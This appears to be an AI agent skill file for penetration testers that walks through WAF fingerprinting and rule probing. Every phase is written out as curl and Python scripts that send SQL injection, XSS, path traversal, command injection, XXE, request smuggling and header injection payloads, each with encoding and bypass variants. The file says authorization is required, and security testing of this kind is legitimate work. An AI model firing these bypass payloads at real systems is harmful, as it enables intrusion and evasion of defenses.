---
name: waf-rule-enumeration
description: >
  WAF rule fingerprinting via payload probing, identifying blocked vs allowed patterns,
  rule gap analysis, false positive generation, bypass surface enumeration, and
  ModSecurity/AWS WAF/Cloudflare rule detection. Use when enumerating WAF rules and
  identifying bypass opportunities.
---

# WAF Rule Enumeration

## Purpose

Systematically fingerprint the Web Application Firewall protecting the target and map
its rule set by sending controlled payloads that trigger or evade specific rules. This
identifies which attack classes are blocked, which bypass techniques succeed, rule
sensitivity thresholds, and gaps in coverage. Understanding the WAF configuration
enables more targeted testing of the underlying application by crafting payloads that
pass through the WAF layer.

## Prerequisites

- Authorized scope with explicit permission for WAF testing
- curl or httpie for precise request control
- wafw00f for initial WAF fingerprinting
- Nmap with http-waf-detect and http-waf-fingerprint scripts
- Python 3.8+ with `requests`
- Burp Suite for request manipulation and response comparison
- SQLMap tamper scripts for SQL injection bypass testing
- Knowledge of common WAF products (ModSecurity, AWS WAF, Cloudflare, Akamai, Imperva)

## Core Workflow

### Phase 1 -- WAF Product Identification

Determine which WAF product is in use before probing rules.

```bash
# wafw00f fingerprinting
wafw00f https://TARGET -a

# Nmap WAF detection
nmap -p 80,443 --script http-waf-detect,http-waf-fingerprint TARGET

# Manual fingerprinting via response headers
curl -sI https://TARGET/ | grep -iE "^(server|x-powered-by|x-cdn|x-cache|cf-ray|x-sucuri|x-amz|x-akamai|x-imperva|x-waf|x-firewall)"

# Trigger a block and inspect the error page
curl -s -A "<script>alert(1)</script>" https://TARGET/
curl -s "https://TARGET/?id=1' OR '1'='1"
curl -s "https://TARGET/?cmd=cat%20/etc/passwd"

# Check for WAF-specific cookies
curl -sI https://TARGET/ | grep -iE "set-cookie.*(incap|visid|__cf|sucuri|barra|akamai)"

# Examine blocked response characteristics
python3 -c "
import requests

target = 'https://TARGET'
payloads = [
    ('XSS', '/?x=<script>alert(1)</script>'),
    ('SQLi', '/?id=1 OR 1=1--'),
    ('RCE', '/?cmd=;cat /etc/passwd'),
    ('LFI', '/?file=../../../etc/passwd'),
    ('XXE', '/?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>'),
]

for name, payload in payloads:
    r = requests.get(f'{target}{payload}', timeout=10, allow_redirects=False)
    print(f'{name}: HTTP {r.status_code} | Len: {len(r.content)} | Server: {r.headers.get(\"Server\", \"N/A\")}')
    if r.status_code in [403, 406, 418, 429, 503]:
        # Check for WAF signature in response body
        body_lower = r.text.lower()
        for sig in ['cloudflare', 'incapsula', 'imperva', 'akamai', 'sucuri', 'modsecurity',
                     'aws waf', 'access denied', 'blocked', 'forbidden', 'web application firewall']:
            if sig in body_lower:
                print(f'  WAF signature: {sig}')
"
```

### Phase 2 -- SQL Injection Rule Probing

Identify which SQL injection patterns are blocked and which pass through.

```bash
python3 -c "
import requests
from urllib.parse import quote

target = 'https://TARGET/'

sqli_payloads = [
    # Basic tests
    (\"Single quote\", \"?id=1'\"),
    (\"Double quote\", '?id=1\"'),
    (\"OR 1=1\", '?id=1 OR 1=1'),
    (\"OR true\", '?id=1 OR true'),
    (\"UNION SELECT\", '?id=1 UNION SELECT 1,2,3'),
    (\"UNION ALL SELECT\", '?id=1 UNION ALL SELECT 1,2,3'),
    
    # Encoding bypasses
    (\"URL encoded OR\", '?id=1%20%4F%52%201%3D1'),
    (\"Double URL encode\", '?id=1%2520OR%25201%253D1'),
    (\"Unicode OR\", '?id=1 \\u004FR 1=1'),
    
    # Comment bypasses
    (\"Inline comment\", '?id=1/*!UNION*//*!SELECT*/1,2,3'),
    (\"Version comment\", '?id=1/*!50000UNION*//*!50000SELECT*/1,2,3'),
    (\"Dash comment\", '?id=1-- -'),
    (\"Hash comment\", '?id=1%23'),
    
    # Whitespace bypasses
    (\"Tab instead of space\", '?id=1%09OR%091=1'),
    (\"Newline instead of space\", '?id=1%0aOR%0a1=1'),
    (\"No space\", '?id=1%27OR%271%27=%271'),
    
    # Case variation
    (\"Mixed case\", '?id=1 uNiOn SeLeCt 1,2,3'),
    (\"All caps\", '?id=1 UNION SELECT 1,2,3'),
    
    # Function-based
    (\"CONCAT\", '?id=1 AND CONCAT(1,2)'),
    (\"CHAR\", '?id=CHAR(49)'),
    (\"HEX\", '?id=0x31'),
]

print(f'{\"Payload\":40s} | Status | Blocked')
print('-' * 70)
baseline = requests.get(target, timeout=10)
base_len = len(baseline.content)

for name, payload in sqli_payloads:
    try:
        r = requests.get(f'{target}{payload}', timeout=10, allow_redirects=False)
        blocked = r.status_code in [403, 406, 418, 429, 503] or len(r.content) < base_len // 2
        status = 'BLOCKED' if blocked else 'PASSED'
        print(f'{name:40s} | {r.status_code:6d} | {status}')
    except Exception as e:
        print(f'{name:40s} | ERROR  | {str(e)[:30]}')
"
```

### Phase 3 -- XSS Rule Probing

Map cross-site scripting rule coverage and identify gaps.

```bash
python3 -c "
import requests

target = 'https://TARGET/'

xss_payloads = [
    # Basic XSS
    ('script tag', '?x=<script>alert(1)</script>'),
    ('img onerror', '?x=<img src=x onerror=alert(1)>'),
    ('svg onload', '?x=<svg onload=alert(1)>'),
    ('body onload', '?x=<body onload=alert(1)>'),
    ('iframe src', '?x=<iframe src=javascript:alert(1)>'),
    
    # Encoding bypasses
    ('HTML entities', '?x=&#60;script&#62;alert(1)&#60;/script&#62;'),
    ('Unicode escape', '?x=\\u003cscript\\u003ealert(1)\\u003c/script\\u003e'),
    ('Hex encoding', '?x=%3Cscript%3Ealert(1)%3C/script%3E'),
    ('Double encode', '?x=%253Cscript%253Ealert(1)%253C%252Fscript%253E'),
    
    # Event handler variations
    ('onmouseover', '?x=\"onmouseover=\"alert(1)'),
    ('onfocus autofocus', '?x=<input onfocus=alert(1) autofocus>'),
    ('onblur', '?x=<input onblur=alert(1) autofocus><input autofocus>'),
    
    # Tag/attribute bypasses
    ('case variation', '?x=<ScRiPt>alert(1)</ScRiPt>'),
    ('null byte', '?x=<scr%00ipt>alert(1)</scr%00ipt>'),
    ('backtick', '?x=<img src=x onerror=alert\`1\`>'),
    ('no quotes', '?x=<img src=x onerror=alert(1)>'),
    ('no parentheses', '?x=<img src=x onerror=alert\`1\`>'),
    
    # Protocol handlers
    ('javascript URI', '?x=javascript:alert(1)'),
    ('data URI', '?x=data:text/html,<script>alert(1)</script>'),
    ('vbscript', '?x=vbscript:MsgBox(1)'),
    
    # Exotic vectors
    ('details open', '?x=<details open ontoggle=alert(1)>'),
    ('math', '?x=<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>'),
    ('template', '?x={{constructor.constructor(\"alert(1)\")()}}'),
]

baseline = requests.get(target, timeout=10)
print(f'{\"Payload\":30s} | Status | Result')
print('-' * 65)

for name, payload in xss_payloads:
    try:
        r = requests.get(f'{target}{payload}', timeout=10, allow_redirects=False)
        blocked = r.status_code in [403, 406, 418, 429, 503]
        status = 'BLOCKED' if blocked else 'PASSED'
        print(f'{name:30s} | {r.status_code:6d} | {status}')
    except Exception as e:
        print(f'{name:30s} | ERROR  | {str(e)[:30]}')
"
```

### Phase 4 -- Path Traversal and Command Injection Rule Probing

Test file inclusion and command injection pattern detection.

```bash
python3 -c "
import requests

target = 'https://TARGET/'

payloads = [
    # Path traversal
    ('Basic LFI', '?file=../../../etc/passwd'),
    ('Null byte LFI', '?file=../../../etc/passwd%00'),
    ('Double encode LFI', '?file=..%252f..%252f..%252fetc%252fpasswd'),
    ('UTF-8 overlong', '?file=..%c0%af..%c0%afetc%c0%afpasswd'),
    ('Dot filter bypass', '?file=....//....//....//etc/passwd'),
    ('Backslash', '?file=..\\\\..\\\\..\\\\etc\\\\passwd'),
    
    # Command injection
    ('Semicolon', '?cmd=;id'),
    ('Pipe', '?cmd=|id'),
    ('Backtick', '?cmd=\`id\`'),
    ('Dollar paren', '?cmd=\$(id)'),
    ('Ampersand', '?cmd=&id'),
    ('Newline', '?cmd=%0aid'),
    ('Tab', '?cmd=%09id'),
    
    # Command injection encoded
    ('URL encode semi', '?cmd=%3Bid'),
    ('Double encode pipe', '?cmd=%257Cid'),
    ('Wildcard', '?cmd=/???/??t /???/p??s??'),
]

print(f'{\"Payload\":30s} | Status | Result')
print('-' * 65)
for name, payload in payloads:
    try:
        r = requests.get(f'{target}{payload}', timeout=10, allow_redirects=False)
        blocked = r.status_code in [403, 406, 418, 429, 503]
        print(f'{name:30s} | {r.status_code:6d} | {\"BLOCKED\" if blocked else \"PASSED\"}')
    except Exception as e:
        print(f'{name:30s} | ERROR  | {str(e)[:30]}')
"
```

### Phase 5 -- Request Smuggling and Header Injection Probing

Test WAF handling of malformed requests and header attacks.

```bash
# Test transfer-encoding manipulation
curl -s -H "Transfer-Encoding: chunked" \
  -H "Transfer-Encoding: identity" \
  -X POST https://TARGET/ -d "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: TARGET\r\n\r\n"

# Test Content-Length / Transfer-Encoding conflict
curl -s -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  -X POST https://TARGET/ -d "0\r\n\r\n"

# Host header injection
curl -sI -H "Host: evil.com" https://TARGET/
curl -sI -H "Host: TARGET" -H "X-Forwarded-Host: evil.com" https://TARGET/

# CRLF injection in headers
curl -s -H "X-Custom: test%0d%0aInjected: header" https://TARGET/

# Oversized headers
python3 -c "
import requests
target = 'https://TARGET/'
# Test if WAF has header size limits
for size in [1000, 5000, 10000, 50000]:
    headers = {'X-Custom': 'A' * size}
    try:
        r = requests.get(target, headers=headers, timeout=10)
        print(f'Header size {size}: HTTP {r.status_code}')
    except Exception as e:
        print(f'Header size {size}: {str(e)[:50]}')
"
```

### Phase 6 -- WAF-Specific Rule Set Detection

Identify the specific rule set version and configuration.

```bash
# ModSecurity CRS detection
# Trigger paranoia level detection
python3 -c "
import requests

target = 'https://TARGET/'

# PL1 triggers (basic)
pl1 = ['?id=1 OR 1=1', '?x=<script>', '?cmd=;id']
# PL2 triggers (additional)
pl2 = ['?id=1/**/OR/**/1=1', '?x=javascript:', '?x=on\x00error=']
# PL3 triggers (strict)
pl3 = ['?id=1 and 1', '?x=expression(', '?x=url(']
# PL4 triggers (extremely strict)
pl4 = ['?id=select', '?x=script', '?id=union']

for level, payloads in [('PL1', pl1), ('PL2', pl2), ('PL3', pl3), ('PL4', pl4)]:
    blocked = 0
    for p in payloads:
        r = requests.get(f'{target}{p}', timeout=10, allow_redirects=False)
        if r.status_code in [403, 406, 418, 429, 503]:
            blocked += 1
    print(f'{level}: {blocked}/{len(payloads)} blocked')
"

# AWS WAF rule group detection
# Cloudflare security level detection
curl -sI "https://TARGET/?test=1'OR'1'='1" | grep -i "cf-ray\|cf-cache"

# Check for ModSecurity error pages
curl -s "https://TARGET/?x=<script>alert(1)</script>" | grep -i "modsecurity\|mod_security\|OWASP"
```

### Phase 7 -- Bypass Consolidation and Reporting

Consolidate all bypass findings into actionable categories.

```bash
python3 -c "
# Summary template for WAF rule enumeration findings

findings = {
    'waf_product': 'IDENTIFIED_WAF',
    'version': 'VERSION_IF_KNOWN',
    'rule_set': 'CRS/CUSTOM',
    'sqli_rules': {
        'blocked': ['basic OR 1=1', 'UNION SELECT', 'standard quotes'],
        'bypassed': ['inline comments', 'hex encoding', 'case variation'],
    },
    'xss_rules': {
        'blocked': ['script tags', 'basic event handlers', 'javascript: URI'],
        'bypassed': ['exotic tags', 'template injection', 'encoding chains'],
    },
    'lfi_rules': {
        'blocked': ['basic traversal', 'null bytes'],
        'bypassed': ['double encoding', 'UTF-8 overlong', 'backslash'],
    },
    'rce_rules': {
        'blocked': ['semicolon', 'pipe', 'backtick'],
        'bypassed': ['newline', 'wildcard', 'tab separation'],
    },
    'coverage_gaps': [
        'No SSRF protection',
        'No XXE protection',
        'Missing rate limiting on specific endpoints',
    ]
}

import json
print(json.dumps(findings, indent=2))
"
```

## Quick Reference

| Task | Command |
|------|---------|
| WAF fingerprint | `wafw00f https://TARGET -a` |
| Nmap WAF detect | `nmap -p 443 --script http-waf-detect TARGET` |
| Trigger basic block | `curl -s "TARGET/?x=<script>alert(1)</script>"` |
| SQLi rule test | `curl -s "TARGET/?id=1 OR 1=1"` |
| XSS rule test | `curl -s "TARGET/?x=<img src=x onerror=alert(1)>"` |
| LFI rule test | `curl -s "TARGET/?file=../../../etc/passwd"` |
| Check block page | `curl -sI "TARGET/?x=<script>" \| head -5` |
| Encoding bypass | `curl -s "TARGET/?id=%27%20OR%20%271%27=%271"` |

## Constraints

- Explicit authorization required before WAF testing -- probing generates attack-like traffic
- WAF testing will trigger alerts -- coordinate with the security team
- Do not overwhelm the WAF with rapid-fire probing -- use reasonable delays
- Some WAF products auto-ban source IPs -- test from expendable addresses
- Document all blocked and passed payloads with exact request details
- Do not use actual exploit payloads -- use detection-only probes
- Report bypass findings to the WAF administrator as part of the engagement
- Distinguish between WAF blocks and application-level blocks in findings
